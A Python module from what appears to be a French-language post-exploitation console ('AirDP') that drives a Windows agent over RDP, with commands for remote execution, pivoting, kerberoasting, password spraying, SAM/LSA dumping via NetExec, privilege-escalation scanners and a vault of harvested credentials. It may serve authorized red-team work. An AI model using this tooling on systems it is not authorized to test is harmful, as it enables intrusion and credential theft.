import getpass
import os
import shlex
import subprocess
import sys
import threading
import time

from . import clipboard as clipmod
from . import color
from . import metrics
from . import pivot as pivotmod
from . import rdp
from . import redact
from . import security
from .agent import AgentClient
from .util import SESSIONS, parse_target, read_json, session_dir, tail


def _safe_split(text):
    try:
        return shlex.split(text)
    except ValueError:
        return text.split()


def _ask(label, default=None):
    prompt = label
    if default:
        prompt += f" [{default}]"
    prompt += " : "
    if not sys.stdin.isatty():
        line = sys.stdin.readline()
        if line == "":
            raise EOFError
        value = line.strip()
    else:
        try:
            value = input(prompt).strip()
        except EOFError:
            raise
    if not value and default:
        return default
    return value


def _ask_secret(label, default=None):
    prompt = label
    if default:
        prompt += " [Entrée = valeur précédente]"
    prompt += " : "
    if not sys.stdin.isatty():
        line = sys.stdin.readline()
        if line == "":
            raise EOFError
        value = line.rstrip("\r\n")
    else:
        try:
            value = getpass.getpass(prompt)
        except EOFError:
            raise
    if value == "" and default is not None:
        return default
    return value


def _saved_targets():
    out = []
    if SESSIONS.is_dir():
        for d in sorted(SESSIONS.iterdir()):
            if not d.is_dir():
                continue
            st = read_json(d / "session.json", {}) or {}
            target = st.get("target")
            if not target:
                pv = read_json(d / "pivot.json", {}) or {}
                target = pv.get("target")
            if target and target not in out:
                out.append(target)
    try:
        from .vault import load_profiles

        for t in sorted(load_profiles().keys()):
            if t not in out:
                out.append(t)
    except Exception:
        pass
    return out


def _session_line(target):
    up = rdp.is_up(target)
    client = AgentClient(target)
    age = client.heartbeat_age()
    if client.alive(max_age=10.0):
        agent = "up"
    elif age is not None and age <= 10.0:
        agent = "disconnected"
    else:
        agent = "stale" if age is not None else "down"
    pv = pivotmod.pivot_status(target)
    pstate = pv.get("status", "none") if pv else "none"
    return f"rdp={'up' if up else 'down'} agent={agent} pivot={pstate}"


def _split_login(login):
    login = (login or "").strip()
    if "\\" in login:
        domain, user = login.split("\\", 1)
        return domain, user
    if "@" in login:
        user, domain = login.rsplit("@", 1)
        return domain, user
    return "", login


def _cleanup_target_session(target):
    try:
        from .extras import clean_windows, stop_all_portfwd, stop_socks5

        try:
            clean_windows(target, clean_all=False)
        except Exception:
            pass
        stop_all_portfwd(target)
        stop_socks5(target)
    except Exception:
        pass
    try:
        clipmod.stop_sync(target)
    except Exception:
        pass
    try:
        pivotmod.pivot_down(target)
    except Exception:
        pass
    try:
        rdp.stop_session(target)
    except Exception:
        pass


ENUM_MODULES = ("users", "groups", "computers", "trusts", "acls", "gpos", "spns")
PRIVESC_MODULES = ("peas", "winpeas", "powerup", "seatbelt")
WINPEAS_CHECKS = (
    "systeminfo",
    "eventsinfo",
    "userinfo",
    "processinfo",
    "servicesinfo",
    "soapclientinfo",
    "applicationsinfo",
    "networkinfo",
    "networkscan",
    "activedirectoryinfo",
    "cloudinfo",
    "windowscreds",
    "registryinfo",
    "browserinfo",
    "filesinfo",
    "fileanalysis",
    "all",
)
SEATBELT_GROUPS = (
    "-group=all",
    "-group=system",
    "-group=user",
    "-group=hosts",
    "-group=slack",
    "-group=chrome",
    "-group=remote",
    "-group=windows",
)

COMMANDS = [
    "help", "?", "status", "exec", "shell", "upload", "download", "push", "pull",
    "clip", "pivot", "privesc", "bloodhound", "sharphound", "bootstrap",
    "setup", "reconnect", "screen", "screenshot", "bg", "background", "jobs",
    "attach", "kill", "tasks", "loot", "modules", "doctor", "clean", "portfwd", "route",
    "socks5", "sessions", "journal", "use", "switch", "savecreds", "loadcreds",
    "unlock", "profiles", "profile", "listener", "ad", "powerview", "pv", "smb",
    "ldap", "winrm", "nxc", "netexec", "tickets", "secrets", "hop", "opsec",
    "creds", "discovered", "playbook", "playbooks", "par", "parallel",
    "cmd", "native", "native-exec", "spray", "kerberoast", "kerb",
    "asreproast", "asrep", "enum",
    "config", "down", "exit", "quit", "script", "run", "bundle", "metrics", "vault",
    "memexec", "catalog", "report", "recover",
]


def _path_completions(prefix):
    import glob
    if prefix.startswith('"') or prefix.startswith("'"):
        return
    orig = prefix
    exp = os.path.expanduser(prefix)
    if not prefix:
        pattern = "*"
    elif os.path.isdir(exp) and not prefix.endswith("/"):
        pattern = exp + "/*"
    else:
        pattern = exp + "*"
    try:
        matches = sorted(glob.glob(pattern))[:200]
    except Exception:
        matches = []
    home = os.path.expanduser("~")
    for m in matches:
        display = m
        if m.startswith(home + "/"):
            display = "~" + m[len(home):]
        text = display + ("/" if os.path.isdir(m) else "")
        yield text, -len(orig)


REMOTE_PATH_COMMANDS = {
    "cd", "chdir", "dir", "ls", "type", "cat", "more", "del", "erase",
    "mkdir", "md", "rmdir", "rd", "copy", "move", "set-location",
    "get-childitem", "gci", "get-content", "gc", "remove-item", "ri",
    "copy-item", "cpi", "move-item", "mi", "new-item", "ni", "test-path",
    "notepad",
}


class AirDPCompleter:
    def __init__(self, target=None):
        self.target = target
        self._fs_cache = {}
        self._fs_cache_lock = threading.Lock()
        try:
            from prompt_toolkit.completion import Completer, Completion

            self._Completer = Completer
            self._Completion = Completion
        except Exception:
            self._Completer = None
            self._Completion = None

    async def get_completions_async(self, document, complete_event):
        for completion in self.get_completions(document, complete_event):
            yield completion

    def _remote_listing(self, path):
        if not self.target:
            return None
        cache_key = (self.target, path)
        now = time.time()
        if path != ".":
            with self._fs_cache_lock:
                cached = self._fs_cache.get(cache_key)
                if cached and cached[0] > now:
                    return cached[1]
        try:
            from . import broker, tunnel

            st = broker.target_status(self.target, timeout=0.4)
            if not st or not st.get("agent_connected"):
                data = None
            else:
                res = tunnel.fs_list(AgentClient(self.target), path, timeout=1.2)
                data = res if res.get("ok") else None
        except Exception:
            data = None
        with self._fs_cache_lock:
            self._fs_cache[cache_key] = (now + 2.0, data)
        return data

    def _remote_path_completions(self, cmd, word):
        quoted = word.startswith('"')
        w = word[1:] if quoted else word
        sep_pos = max(w.rfind("\\"), w.rfind("/"))
        if sep_pos >= 0:
            parent = w[: sep_pos + 1]
            prefix = w[sep_pos + 1 :]
        else:
            parent = ""
            prefix = w
        listing = self._remote_listing(parent or ".")
        if not listing:
            return
        sep = str(listing.get("sep") or "\\")
        entries = listing.get("entries") or []
        dirs_only = cmd in ("cd", "chdir", "set-location")
        matches = []
        plower = prefix.lower()
        for entry in entries:
            if not isinstance(entry, dict):
                continue
            name = str(entry.get("name") or "")
            if not name:
                continue
            is_dir = bool(entry.get("is_dir"))
            if dirs_only and not is_dir:
                continue
            if plower and not name.lower().startswith(plower):
                continue
            matches.append((not is_dir, name.lower(), name, is_dir))
        matches.sort()
        replace_len = len(prefix) + (1 if quoted else 0)
        for _is_file, _low, name, is_dir in matches[:200]:
            if " " in name or quoted:
                comp = '"' + name + '"'
                if is_dir:
                    comp += sep
            else:
                comp = name + (sep if is_dir else "")
            yield self._Completion(comp, start_position=-replace_len)

    def get_completions(self, document, complete_event):
        if self._Completion is None:
            return
        Completion = self._Completion
        text = document.text_before_cursor
        stripped = text.lstrip()
        if " " not in stripped:
            word = stripped
            for c in COMMANDS:
                if c.startswith(word.lower()):
                    yield Completion(c, start_position=-len(word))
            exact = word.lower()
            if exact == "enum":
                for v in ENUM_MODULES:
                    yield Completion(f"enum {v}", start_position=-len(word))
            elif exact == "privesc":
                for v in PRIVESC_MODULES:
                    yield Completion(f"privesc {v}", start_position=-len(word))
            return
        parts = stripped.split()
        if not parts:
            return
        cmd = parts[0].lower()
        trailing = stripped.endswith(" ")
        arg_index = (len(parts) - 1) if not trailing else len(parts)
        word = "" if trailing else parts[-1]
        if text.endswith(" ") or text.endswith("\t"):
            word = ""
        if cmd in ("upload", "push") and arg_index == 1:
            for t, sp in _path_completions(word):
                yield Completion(t, start_position=sp)
            return
        if cmd in ("download", "pull") and arg_index == 2:
            for t, sp in _path_completions(word):
                yield Completion(t, start_position=sp)
            return
        if cmd == "clip" and arg_index == 1:
            for sub in ("get", "set", "sync", "stop", "files", "putfile", "getfiles"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd == "pivot":
            if word.startswith("--"):
                opts = ["--mode", "--interface", "--bind-port", "--kali-ip", "--agent-timeout", "--proxy-bin", "--agent-exe"]
                for o in opts:
                    if o.startswith(word):
                        yield Completion(o, start_position=-len(word))
                return
            if arg_index == 1:
                for sub in ("up", "down", "status", "log"):
                    if sub.startswith(word.lower()):
                        yield Completion(sub, start_position=-len(word))
                return
            if arg_index >= 2 and not trailing:
                prev = parts[-2].lower()
                if prev == "--mode":
                    for m in ("auto", "reverse", "bind", "rdp"):
                        if m.startswith(word.lower()):
                            yield Completion(m, start_position=-len(word))
                    return
            return
        if cmd in ("creds", "discovered") and arg_index == 1:
            for sub in ("list", "use", "clear", "show"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd in ("playbook", "playbooks") and arg_index == 1:
            for sub in ("list", "run", "done", "undo"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd == "playbook" and arg_index == 2 and parts[1].lower() == "run":
            for sub in ("all", "--yes"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd == "journal" and arg_index == 1:
            for sub in ("search", "encrypt", "decrypt"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd == "portfwd" and arg_index == 1:
            for sub in ("add", "list", "del", "remove", "stop"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd == "route" and arg_index == 1:
            for sub in ("list", "add", "del"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        if cmd == "socks5" and arg_index == 1:
            for sub in ("start", "stop", "status"):
                if sub.startswith(word.lower()):
                    yield Completion(sub, start_position=-len(word))
            return
        def _values(values, used=()):
            used_l = {str(u).lower() for u in used}
            for v in values:
                if str(v).lower() in used_l:
                    continue
                if str(v).lower().startswith(word.lower()):
                    yield Completion(v, start_position=-len(word))
            return

        if cmd == "enum" and arg_index >= 1:
            if trailing:
                used = parts[1:]
            else:
                used = parts[1:-1]
            for comp in _values(ENUM_MODULES, used):
                yield comp
            return
        if cmd == "privesc":
            if arg_index == 1:
                for comp in _values(PRIVESC_MODULES):
                    yield comp
                return
            if arg_index >= 2:
                mod = parts[1].lower()
                if mod in ("peas", "winpeas"):
                    used = parts[2:] if trailing else parts[2:-1]
                    for comp in _values(WINPEAS_CHECKS, used):
                        yield comp
                elif mod in ("seatbelt", "sb"):
                    if word.startswith("-") or not word:
                        for comp in _values(SEATBELT_GROUPS):
                            yield comp
                return
        if cmd == "memexec" and arg_index == 1:
            try:
                from . import catalog

                for r in catalog.list_tools():
                    if r.get("available") and r.get("name", "").startswith(word.lower()):
                        yield Completion(r["name"], start_position=-len(word))
            except Exception:
                pass
            return
        if cmd in ("use", "switch") and arg_index == 1:
            try:
                for t in _saved_targets():
                    if t.lower().startswith(word.lower()):
                        yield Completion(t, start_position=-len(word))
            except Exception:
                pass
            return
        if cmd == "report":
            if arg_index == 1 and not word.startswith("-"):
                for comp in _values(("md", "html", "json")):
                    yield comp
                return
            if word.startswith("-") or arg_index > 1:
                prev = parts[-1].lower() if trailing and parts else (parts[-2].lower() if len(parts) >= 2 else "")
                if prev == "--format" or arg_index == 2 and len(parts) >= 2 and parts[-2].lower() == "--format":
                    for comp in _values(("md", "html", "json")):
                        yield comp
                    return
                for opt in ("--format", "--output"):
                    if opt.startswith(word):
                        yield Completion(opt, start_position=-len(word))
                return
        if cmd in ("status", "statut") and word.startswith("-"):
            if "--full".startswith(word):
                yield Completion("--full", start_position=-len(word))
            return
        if cmd == "clean" and word.startswith("-"):
            if "--all".startswith(word):
                yield Completion("--all", start_position=-len(word))
            return
        if cmd == "catalog" and word.startswith("-"):
            if "--json".startswith(word):
                yield Completion("--json", start_position=-len(word))
            return
        if cmd == "secret":
            if arg_index == 1:
                for comp in _values(("list", "set", "delete")):
                    yield comp
                return
            for opt in ("--reveal", "--json"):
                if opt.startswith(word):
                    yield Completion(opt, start_position=-len(word))
            return
        if cmd == "vault":
            if arg_index == 1:
                for comp in _values(("lock", "unlock", "status")):
                    yield comp
                return
        if cmd in ("bloodhound", "sharphound") and word.startswith("-"):
            for o in ("-c", "--zipfilename", "--domain", "--searchforest", "--stealth", "--threads"):
                if o.startswith(word):
                    yield Completion(o, start_position=-len(word))
            return
        if cmd in REMOTE_PATH_COMMANDS and arg_index >= 1 and "|" not in stripped and ";" not in stripped:
            if word.startswith("-"):
                return
            for completion in self._remote_path_completions(cmd, word):
                yield completion
            return


class _ReadlineCompleter:
    def __init__(self, target=None):
        self.target = target
        self._matches = []

    def complete(self, text, state):
        if state == 0:
            try:
                import readline

                line = readline.get_line_buffer()
                from prompt_toolkit.document import Document

                comps = AirDPCompleter(self.target).get_completions(Document(line, len(line)), None)
                self._matches = [c.text for c in comps]
            except Exception:
                self._matches = [c for c in COMMANDS if c.startswith(text)]
        if state < len(self._matches):
            return self._matches[state]
        return None


def _enable_readline(target, hist_path):
    try:
        import readline

        try:
            if hist_path.exists():
                readline.read_history_file(str(hist_path))
        except Exception:
            pass
        try:
            readline.set_history_length(1000)
        except Exception:
            pass
        try:
            readline.set_completer_delims(" \t\n")
        except Exception:
            pass
        try:
            readline.set_completer(_ReadlineCompleter(target).complete)
        except Exception:
            pass
        try:
            readline.parse_and_bind("tab: complete")
        except Exception:
            pass
        return readline
    except Exception:
        return None


class AirDPConsole:
    def __init__(self, target, rdp_password, rdp_login, win_login, win_domain, win_user, win_pass):
        self.target = target
        self.rdp_password = rdp_password
        self.rdp_login = rdp_login
        self.win_login = win_login
        self.win_domain = win_domain
        self.win_user = win_user
        self.win_pass = win_pass
        secret_keys = {"AIRDP_WIN_PASS", "WINPASS", "AIRDP_PASSWORD", "AIRDP_VAULT_PASSWORD"}
        self.local_env = {k: v for k, v in os.environ.items() if k not in secret_keys}
        self.local_env.update(
            {
                "AIRDP_TARGET": target,
                "AIRDP_WIN_USER": win_user,
                "AIRDP_WIN_DOMAIN": win_domain,
                "AIRDP_WIN_LOGIN": win_login,
                "WINUSER": win_user,
                "WINDOMAIN": win_domain,
            }
        )

    def _redact_str(self, text):
        redact.register_secret(self.rdp_password)
        redact.register_secret(self.win_pass)
        return redact.redact_text(text, extra_secrets=(self.rdp_password, self.win_pass))

    def _redact_obj(self, obj):
        if isinstance(obj, str):
            return self._redact_str(obj)
        if isinstance(obj, list):
            return [self._redact_obj(x) for x in obj]
        if isinstance(obj, dict):
            return {k: self._redact_obj(v) for k, v in obj.items()}
        return obj

    def _journal(self, event, **data):
        import json
        import os as _os

        rec = {"ts": time.time(), "event": event}
        rec.update(data)
        rec = self._redact_obj(rec)
        try:
            p = session_dir(self.target) / "journal.jsonl"
            p.parent.mkdir(parents=True, exist_ok=True)
            with open(p, "a", encoding="utf-8") as f:
                f.write(json.dumps(rec, ensure_ascii=False, default=str) + "\n")
            try:
                _os.chmod(p, 0o600)
            except Exception:
                pass
        except Exception:
            pass

    def _auto_creds_args(self):
        try:
            from . import nxc as nxcmod
            from . import vault as vaultmod

            active = vaultmod.get_active_cred(self.target)
            if active:
                args = nxcmod.cred_nxc_args(active)
                if args:
                    return args
        except Exception:
            pass
        args = []
        if self.win_user:
            args += ["-u", self.win_user]
            if self.win_pass is not None:
                args += ["-p", self.win_pass]
            if self.win_domain:
                args += ["-d", self.win_domain]
        return args

    def _run_local_nxc(self, tokens):
        from . import nxc as nxcmod
        from . import vault as vaultmod

        args = list(tokens)
        if not any(t in ("-u", "--username", "--usernames", "-H", "--hashes") for t in args):
            args += self._auto_creds_args()
        rc, text = nxcmod.run_nxc(args, env=self.local_env)
        try:
            parsed = nxcmod.parse_nxc_output(text)
        except Exception as e:
            print(f"[!] parsing NetExec: {e}", file=sys.stderr)
            return rc
        summary = nxcmod.format_summary(parsed)
        if summary:
            print(color.colorize_text(summary))
        entries = nxcmod.vault_entries(parsed, self.target)
        if entries:
            try:
                added, updated, total = vaultmod.merge_discovered(entries)
                if added or updated:
                    print(
                        f"[+] Coffre chiffré: +{added} identifiant(s), {updated} mis à jour "
                        f"({total} au total) — 'creds' pour lister"
                    )
            except Exception as e:
                print(f"[!] Coffre non mis à jour: {e}", file=sys.stderr)
        suggestions = nxcmod.build_playbook_suggestions(self.target, parsed)
        if suggestions:
            try:
                added, updated, total = vaultmod.add_playbooks(self.target, suggestions)
                if added or updated:
                    print(
                        f"[+] Playbooks: +{added}, {updated} mis à jour ({total} au total) "
                        "— 'playbook' pour lister, 'playbook run <n>' pour exécuter"
                    )
            except Exception as e:
                print(f"[!] Playbooks non enregistrés: {e}", file=sys.stderr)
        return rc

    def _cmd_creds(self, rest):
        from . import vault as vaultmod

        toks = _safe_split(rest) if rest.strip() else []
        sub = toks[0].lower() if toks else "list"
        try:
            items = vaultmod.vault_discovered()
        except Exception as e:
            print(f"[!] {e}", file=sys.stderr)
            return
        if sub in ("clear", "none", "reset"):
            vaultmod.clear_active_cred(self.target)
            print("[+] contexte d'authentification effacé (retour aux identifiants de session)")
            return
        if sub in ("use", "select", "set"):
            if len(toks) < 2:
                print("usage: creds use <n|id>")
                return
            arg = toks[1]
            chosen = None
            if arg.isdigit() and 1 <= int(arg) <= len(items):
                chosen = items[int(arg) - 1]
            else:
                chosen = next((e for e in items if e.get("id") == arg), None)
            if not chosen:
                print("[!] identifiant introuvable", file=sys.stderr)
                return
            vaultmod.set_active_cred(self.target, chosen.get("id"))
            login = (f"{chosen.get('domain')}\\" if chosen.get("domain") else "") + str(chosen.get("user") or "")
            print(f"[+] contexte d'auth actif: {login} ({chosen.get('kind', 'cred')}) — utilisé par nxc/playbooks")
            return
        active = None
        try:
            active = vaultmod.get_active_cred(self.target)
        except Exception:
            active = None
        reveal_all = bool(toks and sub in ("show", "reveal", "--show", "-s"))
        reveal_idx = None
        if reveal_all and len(toks) > 1:
            try:
                reveal_idx = int(toks[1])
            except Exception:
                reveal_idx = None
        if not items:
            print("aucun identifiant découvert dans le coffre")
            return
        for i, e in enumerate(items, 1):
            reveal = reveal_all and (reveal_idx is None or reveal_idx == i)
            login = (f"{e.get('domain')}\\" if e.get("domain") else "") + str(e.get("user") or "")
            secret = e.get("password") or e.get("hash") or ""
            if secret and not reveal:
                secret = "***"
            host = e.get("host") or ""
            proto = e.get("protocol") or ""
            tag = " (Pwn3d!)" if e.get("pwned") else ""
            mark = "*" if active and e.get("id") == active.get("id") else " "
            print(f"[{i}]{mark} {e.get('kind', 'cred'):<8} {login}:{secret} [{proto} {host}]{tag}".rstrip())
        print("[i] 'creds use <n|id>', 'creds clear', 'creds show [n]'")

    def _playbook_execute(self, entry):
        kind = str(entry.get("kind") or "nxc")
        if kind == "nxc":
            tokens = entry.get("tokens")
            if not isinstance(tokens, list) or not tokens:
                toks = shlex.split(str(entry.get("command") or ""))
                if toks and toks[0].lower() == "secrets":
                    tokens = ["smb"] + toks[1:] + ["--sam", "--lsa"]
                elif toks and toks[0].lower() in ("nxc", "netexec"):
                    tokens = toks[1:]
                else:
                    tokens = toks
            return self._run_local_nxc(tokens)
        if kind == "remote":
            self._remote(entry.get("ps") or entry.get("command") or "")
            return 0
        if kind == "bloodhound":
            from .playbook import run_bloodhound

            return run_bloodhound(self.target, None, creds=(self.win_user, self.win_pass, self.win_domain))
        if kind == "peas":
            from .playbook import run_peas

            return run_peas(self.target, None, creds=(self.win_user, self.win_pass, self.win_domain))
        print(f"[!] type de playbook inconnu: {kind}", file=sys.stderr)
        return 1

    def _cmd_playbook(self, rest):
        from . import vault as vaultmod

        toks = _safe_split(rest) if rest.strip() else []
        sub = toks[0].lower() if toks else "list"
        try:
            entries = vaultmod.list_playbooks(self.target, include_done=True)
        except Exception as e:
            print(f"[!] {e}", file=sys.stderr)
            return
        if sub in ("list", "ls", "playbook", "playbooks") or not rest.strip():
            if not entries:
                print("aucun playbook pour cette cible")
                return
            for i, e in enumerate(entries, 1):
                state = "OK" if e.get("done") else "  "
                print(f"[{i}] [{state}] {e.get('id')}  {e.get('command')}  — {e.get('reason', '')}")
            print("[i] 'playbook run <n|id|all>' pour exécuter")
            return
        if sub == "run":
            if len(toks) < 2:
                print("usage: playbook run <n|id|all>")
                return
            arg = toks[1]
            try:
                all_entries = vaultmod.list_playbooks(self.target, include_done=True)
            except Exception as e:
                print(f"[!] {e}", file=sys.stderr)
                return
            selected = []
            if arg.lower() in ("all", "--all"):
                selected = [e for e in all_entries if not e.get("done")]
                if selected and "--yes" not in toks and "-y" not in toks:
                    if not sys.stdin.isatty():
                        print("[!] exécution non interactive refusée : ajoutez --yes pour confirmer", file=sys.stderr)
                        return
                    try:
                        ans = input(f"Exécuter {len(selected)} playbook(s) en attente ? [y/N] ").strip().lower()
                    except EOFError:
                        return
                    if ans not in ("y", "yes", "o", "oui"):
                        print("[*] exécution annulée")
                        return
            elif arg.isdigit() and 1 <= int(arg) <= len(all_entries):
                selected = [all_entries[int(arg) - 1]]
            else:
                selected = [e for e in all_entries if e.get("id") == arg]
            if not selected:
                print("[*] aucun playbook à exécuter")
                return
            for e in selected:
                print(f"[*] playbook: {e.get('command')} — {e.get('reason', '')}")
                try:
                    rc = self._playbook_execute(e)
                except KeyboardInterrupt:
                    print("\n[!] playbook interrompu", file=sys.stderr)
                    return
                except Exception as ex:
                    print(f"[!] {ex}", file=sys.stderr)
                    continue
                if rc in (0, None):
                    try:
                        vaultmod.mark_playbook_done(e.get("id"), True)
                    except Exception:
                        pass
                    print(f"[+] playbook terminé: {e.get('command')}")
                else:
                    print(f"[!] playbook rc={rc} (laissé en attente)", file=sys.stderr)
            return
        if sub in ("done", "undo"):
            if len(toks) < 2:
                print("usage: playbook done|undo <n|id>")
                return
            arg = toks[1]
            try:
                all_entries = vaultmod.list_playbooks(self.target, include_done=True)
            except Exception as e:
                print(f"[!] {e}", file=sys.stderr)
                return
            target_entry = None
            if arg.isdigit() and 1 <= int(arg) <= len(all_entries):
                target_entry = all_entries[int(arg) - 1]
            else:
                target_entry = next((e for e in all_entries if e.get("id") == arg), None)
            if target_entry:
                vaultmod.mark_playbook_done(target_entry.get("id"), sub == "done")
                print(f"[+] playbook {'marqué terminé' if sub == 'done' else 'réouvert'}: {target_entry.get('command')}")
            else:
                print("[!] playbook introuvable", file=sys.stderr)
            return
        print("usage: playbook [list [--all]] | run <n|id|all> | done <n|id> | undo <n|id>")

    def _pop_bg_flags(self, toks):
        fg = os.environ.get("AIRDP_FG", "").strip().lower() in ("1", "true", "yes", "on")
        out = []
        for t in toks or []:
            tl = str(t).lower()
            if tl in ("--fg", "--foreground", "--wait"):
                fg = True
            elif tl in ("--bg", "--background"):
                fg = False
            else:
                out.append(t)
        return fg, out

    def _submit_task(self, name, fn):
        from . import tasks

        meta = tasks.submit(self.target, name, fn)
        opened = False
        try:
            opened = bool(tasks.open_terminal(self.target, meta["id"]))
        except Exception:
            opened = False
        print(f"[+] Tâche lancée en arrière-plan : {meta['id']} — {name}")
        if opened:
            print("    Nouvelle fenêtre terminal ouverte pour afficher la sortie en direct.")
        else:
            print(f"    Suivi : attach {meta['id']} | tasks | log: {meta.get('log')}")
        return meta

    def _run_privesc(self, mod, margs, fg=False):
        from . import catalog

        creds = (self.win_user, self.win_pass, self.win_domain)
        if mod in ("peas", "winpeas"):
            from .playbook import run_peas

            _t, _m, _c = self.target, margs, creds
            fn = lambda out=None, _t=_t, _m=_m, _c=_c: run_peas(_t, _m or None, out=out, creds=_c)
        elif mod == "powerup":
            from .playbook import run_powerup

            _t, _m, _c = self.target, margs, creds
            fn = lambda out=None, _t=_t, _m=_m, _c=_c: run_powerup(_t, _m or None, out=out, creds=_c)
        elif mod in ("seatbelt", "sb"):
            _t, _m = self.target, margs
            fn = lambda out=None, _t=_t, _m=_m: catalog.run_tool(_t, "seatbelt", _m or ["-group=all"], out=out)
        else:
            print(f"[!] module privesc inconnu: {mod} (utilisez: {', '.join(PRIVESC_MODULES)})", file=sys.stderr)
            return None
        if fg:
            return fn(out=None)
        self._submit_task(f"privesc {mod}", fn)

    def _print_help(self):
        print(
            """\033[1m── Exécution ──\033[0m
  exec <cmd>                  commande PowerShell sur la cible
  cmd <cmd>                   commande via cmd.exe (worker natif)
  par <cmd>                   runspace parallèle (état PS isolé)
  shell                       shell Windows interactif
  bg <cmd>                    commande en arrière-plan (job)
  tasks                       tâches AirDP longues en arrière-plan
  <texte>                     toute autre ligne est exécutée sur Windows

\033[1m── Fichiers ──\033[0m
  upload <local> [remote]     envoyer un fichier (= push)
  download <remote> [local]   récupérer un fichier (= pull)
  loot                        fichiers récupérés (~/.airdp/loot/)

\033[1m── Attaques AD ──\033[0m
  enum [modules...]           énumération AD (users groups computers trusts acls gpos spns)
  kerberoast                  extraire les hashes TGS (comptes SPN)
  asreproast                  extraire les hashes AS-REP (pas de pré-auth)
  spray <cible> -u <user> -p <pw> [--delay N] [--protocol smb]
                              password spraying via nxc
  secrets <cible>             dump SAM + LSA via nxc
  bloodhound [args]           lancer SharpHound en arrière-plan (--fg pour attendre)
  privesc [module] [args]     modules: peas (défaut), winpeas, powerup, seatbelt
                              (nouvelle fenêtre terminal par défaut ; --fg pour attendre)
  memexec <outil|chemin> [args] exécuter un .NET/PS1 chiffré en mémoire (catalogue)
  catalog                     lister les outils mémoire disponibles
  report [md|html|json]       générer le rapport de mission (loot, creds, commandes)
  recover                     reconnecter session/agent et nettoyer les artefacts
  tickets [purge]             tickets Kerberos Windows
  ad <cmd PowerView>          commande PowerView directe

\033[1m── NetExec ──\033[0m
  nxc <args>                  NetExec avec creds auto (→ coffre + playbooks)
  smb|ldap|winrm <args>       raccourci nxc <protocole>
  playbook [list|run <n|all>] playbooks suggérés par nxc

\033[1m── Credentials ──\033[0m
  creds [list|use <n>|clear]  identifiants découverts / contexte actif
  creds show [n]              afficher un secret (coffre chiffré)
  savecreds / loadcreds       sauvegarder / restaurer le coffre

\033[1m── Réseau & Pivot ──\033[0m
  pivot up [--mode auto]      démarrer le tunnel (reverse|bind|rdp)
  pivot down | status | log
  portfwd add <lport> <h:p>   port forwarding (list | del <lport>)
  socks5 start [port]         proxy SOCKS5 (stop | status)
  route add <cidr> [dev]      route réseau (list | del)
  listener add <a> <to>       reverse listener (list | stop <id>)

\033[1m── Sessions ──\033[0m
  status [--full]             état RDP / agent / pivot
  sessions                    lister les sessions
  use <n|target>              changer de session
  hop <user@host>             nouvelle session RDP (multi-hop)
  profiles                    profils enregistrés

\033[1m── Maintenance ──\033[0m
  bootstrap                   redémarrer l'agent Windows
  setup                       relancer connexion + pivot
  screen                      capture d'écran RDP
  clip get|set|sync|stop      presse-papiers
  modules                     outils disponibles
  doctor                      diagnostic environnement
  opsec                       vérifier Invisi-Shell + staging
  clean                       nettoyer les fichiers temporaires
  config [set <clé> <val>]    configuration
  journal [n|search|encrypt]  journal d'audit (AES-GCM)
  jobs / tasks / attach / kill gestion des jobs et tâches longues en arrière-plan
  down                        tout arrêter et quitter
  exit                        quitter et arrêter la session

\033[1m── Divers ──\033[0m
  !<cmd>                      exécuter une commande locale
  Variables : $AIRDP_TARGET $AIRDP_WIN_USER $AIRDP_WIN_DOMAIN"""
        )

    def _remote(self, cmd, timeout=300.0, parallel=False, engine="auto", colorize=False):
        from .cli import _print_exec_result
        from . import color as colormod

        if not rdp.is_up(self.target):
            print("[!] session RDP non active (essayez 'setup')", file=sys.stderr)
            return
        client = AgentClient(self.target)
        if not client.alive(max_age=10.0):
            print("[!] agent Windows non joignable (essayez 'bootstrap' ou 'setup')", file=sys.stderr)
            return
        streamed = {"n": 0}
        stream_red = redact.StreamRedactor(extra_secrets=(self.rdp_password, self.win_pass))
        lc = None
        if colorize:
            lc = colormod.LineColorizer(lambda s: (sys.stdout.write(s), sys.stdout.flush()))

        def _emit(text):
            if not text:
                return
            if lc is not None:
                lc.feed(text)
            else:
                sys.stdout.write(text)
                sys.stdout.flush()

        try:
            def _live(text):
                try:
                    if text:
                        streamed["n"] += len(text)
                    _emit(stream_red.feed(text))
                except Exception:
                    pass

            resp = client.exec(cmd, timeout=timeout, stream_cb=_live, parallel=parallel, engine=engine)
        except KeyboardInterrupt:
            print("\n[!] commande annulée", file=sys.stderr)
            return
        except Exception as e:
            print(f"[!] {e}", file=sys.stderr)
            return
        try:
            _emit(stream_red.finish())
        except Exception:
            pass
        if not streamed["n"] and resp.get("out"):
            try:
                out_txt = redact.redact_text(resp["out"], extra_secrets=(self.rdp_password, self.win_pass))
                _emit(out_txt)
                if not out_txt.endswith("\n"):
                    _emit("\n")
            except Exception:
                pass
        if lc is not None:
            try:
                lc.finish()
            except Exception:
                pass
        self._journal("exec", cmd=cmd, rc=resp.get("rc"), ok=resp.get("ok"), out=(resp.get("out") or "")[:200000], err=(resp.get("err") or "")[:20000])
        _print_exec_result(resp, include_out=False)
        if not resp.get("ok") or resp.get("rc", 0) != 0:
            if resp.get("rc", 0) != 0:
                print(f"[rc={resp.get('rc')}]", file=sys.stderr)

    def _cmd_clip(self, rest):
        toks = _safe_split(rest) if rest.strip() else []
        if not toks:
            print("usage: clip get | set <texte> | sync [sec] | stop | files | putfile <local> [winpath] | getfiles [destdir]")
            return
        action = toks[0].lower()
        client = AgentClient(self.target)
        creds = (self.win_user, self.win_pass, self.win_domain)
        if action == "get":
            resp = client.clip_get(timeout=10.0)
            text = resp.get("out") or ""
            sys.stdout.write(text)
            if text and not text.endswith("\n"):
                sys.stdout.write("\n")
            sys.stdout.flush()
        elif action == "set":
            text = rest.split(None, 1)[1] if len(rest.split(None, 1)) > 1 else ""
            resp = client.clip_set(text, timeout=10.0)
            if not resp.get("ok"):
                print("[!] clipboard set failed: " + (resp.get("err") or ""), file=sys.stderr)
            else:
                print("[+] clipboard mis à jour sur Windows")
        elif action == "sync":
            interval = 0.8
